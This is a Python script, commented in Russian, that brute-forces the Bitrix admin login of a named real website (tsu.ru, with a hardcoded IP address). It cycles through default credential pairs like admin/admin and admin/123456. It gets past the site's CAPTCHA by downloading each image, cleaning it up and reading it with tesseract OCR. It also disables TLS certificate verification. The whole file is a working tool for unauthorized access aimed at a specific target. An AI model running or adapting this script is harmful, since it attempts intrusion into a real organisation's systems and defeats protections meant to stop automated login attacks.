#!/usr/bin/env python3
"""Вход в админку Bitrix дефолтными парами с распознаванием капчи.

Bitrix на неудачный POST возвращает свежий CAPTCHA_CODE — по нему берётся
картинка, распознаётся tesseract'ом и уходит в следующей попытке.
Пары пробуются по кругу, на пару до трёх распознаваний.

    python3 tools/bitrix_auth.py
"""
import http.client
import json
import re
import socket
import ssl
import subprocess
import sys
import urllib.parse

from PIL import Image, ImageOps, ImageFilter

HOST, IP = "tsu.ru", "91.215.43.223"
FORM = "/bitrix/admin/"
CAPTCHA = "/bitrix/tools/captcha.php?captcha_sid="
UA = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"

PAIRS = [("admin", "admin"), ("admin", "123456"), ("admin", "12345"),
         ("admin", "password"), ("admin", "qwerty"), ("admin", "1")]


class S:
    def __init__(self):
        self.cookie = ""
        self.ctx = ssl.create_default_context()
        self.ctx.check_hostname = False
        self.ctx.verify_mode = ssl.CERT_NONE

    def req(self, method, path, body=None):
        c = socket.create_connection((IP, 443), timeout=10)
        c = self.ctx.wrap_socket(c, server_hostname=HOST)
        h = [f"{method} {path} HTTP/1.1", f"Host: {HOST}", f"User-Agent: {UA}",
             "Accept: */*", "Connection: close"]
        if self.cookie:
            h.append("Cookie: " + self.cookie)
        if body is not None:
            h.append("Content-Type: application/x-www-form-urlencoded")
            h.append(f"Content-Length: {len(body)}")
        c.sendall(("\r\n".join(h) + "\r\n\r\n").encode() + (body or b""))
        raw = b""
        while True:
            b = c.recv(65536)
            if not b:
                break
            raw += b
        c.close()
        head, _, data = raw.partition(b"\r\n\r\n")
        lines = head.decode("latin-1").split("\r\n")
        status = int(re.match(r"HTTP/\d\.\d (\d+)", lines[0]).group(1))
        hd = {}
        for line in lines[1:]:
            k, _, v = line.partition(":")
            hd.setdefault(k.lower(), []).append(v.strip())
        for sc in hd.get("set-cookie", []):
            self.cookie = sc.split(";")[0] + ("; " + self.cookie if self.cookie else "")
        return status, hd, data


def ocr_variants(path):
    im = Image.open(path).convert("L").crop((4, 6, 176, 34))
    im = im.resize((im.width * 6, im.height * 6), Image.LANCZOS)
    im = im.filter(ImageFilter.MedianFilter(3))
    im = ImageOps.autocontrast(im)
    out = []
    for th in (100, 120, 140, 160, 180):
        bw = im.point(lambda p, t=th: 0 if p < t else 255)
        bw.save("cap_bw.png")
        for psm in ("8", "13"):
            r = subprocess.run(
                ["tesseract", "cap_bw.png", "stdout", "--psm", psm, "-c",
                 "tessedit_char_whitelist=abcdefghijkmnpqrstuvwxyz23456789"],
                capture_output=True).stdout.decode("utf-8", "replace").strip()
            r = re.sub(r"[^a-z0-9]", "", r.lower())
            if r and r not in out:
                out.append(r)
    out.sort(key=lambda s: abs(len(s) - 6))
    return out


def login(s, user, pw, sid=None, word=None):
    data = {"AUTH_FORM": "Y", "TYPE": "AUTH", "USER_LOGIN": user,
            "USER_PASSWORD": pw, "Login": "Войти"}
    if sid:
        data["captcha_sid"] = sid
        data["captcha_word"] = word
    return s.req("POST", FORM, urllib.parse.urlencode(data).encode())


def main():
    s = S()
    for user, pw in PAIRS:
        attempts = 30 if (user, pw) == PAIRS[0] else 4
        st, hd, body = login(s, user, pw)
        text = body.decode("utf-8", "replace")
        sid = re.search(r'"CAPTCHA_CODE":"(\w+)"', text)
        words = []
        for attempt in range(attempts):
            if not sid:
                print(f"  {user}:{pw} нет кода капчи: {text[:120]}")
                break
            if not words:
                st, hd, img = s.req("GET", CAPTCHA + sid.group(1))
                open("cap.jpg", "wb").write(img)
                words = ocr_variants("cap.jpg")
                if not words:
                    print(f"  {user}:{pw} капча не распознана")
                    break
            word = words.pop(0)
            st, hd, body = login(s, user, pw, sid.group(1), word)
            text = body.decode("utf-8", "replace")
            if "IS_CAPTCHA_ERROR" not in text:
                print(f"  {user}:{pw} captcha={word!r} -> {st} {text[:150]}")
                print("  ВХОД:", st, hd.get("location"))
                return
            sid_new = re.search(r'"CAPTCHA_CODE":"(\w+)"', text)
            print(f"  {user}:{pw} попытка {attempt+1}/{attempts} captcha={word!r} не принята")
            if sid_new:
                sid = sid_new
                words = []
            if '"ERROR_TYPE":"LOGIN"' in text and words:
                pass


if __name__ == "__main__":
    main()
